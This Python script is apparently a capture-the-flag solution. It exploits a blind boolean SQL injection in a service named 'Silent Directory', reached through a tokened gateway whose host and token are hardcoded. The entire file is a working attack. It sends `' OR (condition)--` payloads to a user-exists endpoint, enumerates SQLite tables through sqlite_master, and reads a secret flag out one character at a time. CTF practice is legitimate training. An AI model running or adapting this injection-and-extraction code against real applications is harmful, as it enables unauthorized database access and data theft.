import argparse
from urllib.parse import parse_qsl, urlparse

import requests


DEFAULT_GATEWAY = (
    "gateway.sanchoi.iahn.hanoi.vn:30038"
    "?fctftoken=eyJleHAiOjE3NzU4ODEyMjAsInJvdXRlIjoidGVhbS0xMC0xNC1zaWxlbnQtZGlyZWN0b3J5LTE3"
    "NzU4Nzk0MTEifQ.EPhyagJN0ZBFXQvXAaONkRbiXupFNPA3oOVFtwf_YpI"
)


def log_step(number, title):
    print(f"[STEP {number}] {title}")


def log_info(message):
    print(f"  - {message}")


def parse_gateway(gateway):
    parsed = urlparse("http://" + gateway)
    base_url = f"{parsed.scheme}://{parsed.netloc}"
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    token = query.get("fctftoken")
    if not token:
        raise SystemExit("Gateway is missing fctftoken")
    return base_url, token


def bootstrap_gateway(session, base_url, token):
    response = session.get(
        f"{base_url}/?fctftoken={token}",
        allow_redirects=False,
        timeout=10,
    )
    if response.status_code != 302:
        raise SystemExit(
            f"Gateway bootstrap failed: HTTP {response.status_code}\n{response.text}"
        )


def check_condition(session, base_url, condition):
    payload = f"zzzzz' OR ({condition})--"
    response = session.get(
        f"{base_url}/api/user-exists",
        params={"u": payload},
        timeout=10,
    )
    if not response.ok:
        raise SystemExit(f"Boolean check failed: HTTP {response.status_code}\n{response.text}")
    return '"exists":true' in response.text


def infer_number(session, base_url, expression, start=1, end=80):
    for value in range(start, end + 1):
        if check_condition(session, base_url, f"{expression}={value}"):
            return value
    raise SystemExit(f"Could not infer numeric value for: {expression}")


def infer_string(session, base_url, expression, length, alphabet):
    result = ""
    for position in range(1, length + 1):
        for char in alphabet:
            condition = f"substr(({expression}),{position},1)='{char}'"
            if check_condition(session, base_url, condition):
                result += char
                log_info(f"Recovered {position}/{length}: {result}")
                break
        else:
            raise SystemExit(f"Could not infer character at position {position}")
    return result


def main():
    parser = argparse.ArgumentParser(
        description="Exploit blind boolean SQL injection in Silent Directory."
    )
    parser.add_argument(
        "--gateway",
        default=DEFAULT_GATEWAY,
        help="Gateway URL in the form host:port?fctftoken=...",
    )
    args = parser.parse_args()

    alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789{}_!-"

    log_step(1, "Parse gateway and bootstrap routed session")
    base_url, gateway_token = parse_gateway(args.gateway)
    session = requests.Session()
    session.trust_env = False
    bootstrap_gateway(session, base_url, gateway_token)
    log_info(f"Base URL: {base_url}")
    log_info(f"Gateway cookie set: {session.cookies.get_dict()}")

    log_step(2, "Confirm blind SQL injection")
    true_case = check_condition(session, base_url, "1=1")
    false_case = check_condition(session, base_url, "1=2")
    log_info(f"Condition 1=1 -> {true_case}")
    log_info(f"Condition 1=2 -> {false_case}")

    log_step(3, "Enumerate schema to find the flag table")
    table_count = infer_number(
        session,
        base_url,
        "(SELECT count(*) FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%')",
        end=10,
    )
    log_info(f"User tables: {table_count}")
    first_table = infer_string(
        session,
        base_url,
        "SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%' ORDER BY name LIMIT 1 OFFSET 0",
        infer_number(
            session,
            base_url,
            "length((SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%' ORDER BY name LIMIT 1 OFFSET 0))",
            end=30,
        ),
        alphabet,
    )
    second_table = infer_string(
        session,
        base_url,
        "SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%' ORDER BY name LIMIT 1 OFFSET 1",
        infer_number(
            session,
            base_url,
            "length((SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%' ORDER BY name LIMIT 1 OFFSET 1))",
            end=30,
        ),
        alphabet,
    )
    log_info(f"Tables found: {first_table}, {second_table}")

    log_step(4, "Extract the flag from secrets.flag")
    flag_length = infer_number(
        session,
        base_url,
        "length((SELECT flag FROM secrets LIMIT 1))",
        end=80,
    )
    log_info(f"Flag length: {flag_length}")
    flag = infer_string(
        session,
        base_url,
        "SELECT flag FROM secrets LIMIT 1",
        flag_length,
        alphabet,
    )

    print()
    print("[RESULT]")
    print(flag)


if __name__ == "__main__":
    main()
